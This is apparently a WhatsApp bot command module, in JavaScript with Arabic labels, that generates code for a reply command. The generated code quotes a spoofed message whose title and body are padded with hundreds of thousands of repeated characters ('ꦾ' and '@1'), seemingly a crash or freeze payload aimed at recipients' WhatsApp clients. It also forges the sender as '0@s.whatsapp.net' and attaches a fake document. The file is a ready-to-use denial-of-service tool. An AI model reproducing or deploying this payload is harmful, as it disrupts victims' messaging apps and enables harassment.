module.exports = {
  name: 'دمجكود',
  aliases: ['linkmerge', 'catboxcode'],
  category: 'أوامر',
  desc: 'يولّد كود ginB مدموج مع الصورة المرسلة أو الرابط',

  execute: async function (ctx) {
    const { gintoki, chatId, m } = ctx;
    const input = m.text?.trim() || '';
    const urlMatch = input.match(/https?:\/\/[^\s]+/);
    const url = urlMatch ? urlMatch[0] : null;

    if (!url) {
      await gintoki.sendMessage(chatId, { text: '⚠️ أرسل الأمر مع رابط الصورة بعده' });
      return;
    }

    const fullCode = `
const ginB = async (from, chatId) => {
  return {
    key: {
      fromMe: false,
      participant: \`0@s.whatsapp.net\`,
      ...(from ? { remoteJid: "0@s.whatsapp.net" } : {})
    },
    message: {
      documentMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4",
        mimetype: "application/vnd.openxmlformats-officedocument.presentationml.slideshow",
        fileName: "⏤͟͟͞͞𝑫𝒂𝒑𝒛𝒚 𝐕𝟏⿻"
      },
      title: "⏤͟͟͞͞𝑮𝒊𝒏𝒕𝒐𝒌𝒊 𝐕𝟏⿻" + "ꦾ".repeat(103000),
      body: {
        text: "⚔️=> ⏤͟͟͞͞𝑮𝒊𝒏𝒕𝒐𝒌𝒊 𝐕𝟏⿻" + "ꦾ".repeat(103000) + "@1".repeat(150000)
      },
      contextInfo: {
        externalAdReply: {
          showAdAttribution: true,
          title: "⏤͟͟͞͞𝑮𝒊𝒏𝒕𝒐𝒌𝒊 𝐕𝟏⿻",
          body: "⏤͟͟͞͞𝑮𝒊𝒏𝒕𝒐𝒌𝒊 𝐕𝟏⿻",
          mediaType: 3,
          renderLargerThumbnail: true,
          thumbnailUrl: "${url}",
          sourceUrl: "${url}"
        }
      }
    },
    contextInfo: {
      mentionedJid: [chatId]
    }
  };
};

module.exports = {
  name: 'اسمعني',
  aliases: [],
  category: 'ردود',
  desc: 'يرد على كلمة اسمعني',
  execute: async function (ctx) {
    const { gintoki, chatId } = ctx;
    const quo = await ginB(false, chatId);
    await gintoki.sendMessage(chatId, { text: 'شتبي خير؟ شو العصبية؟ 😒' }, { quoted: quo });
  }
};
`;

    await gintoki.sendMessage(chatId, { text: fullCode });
  }
};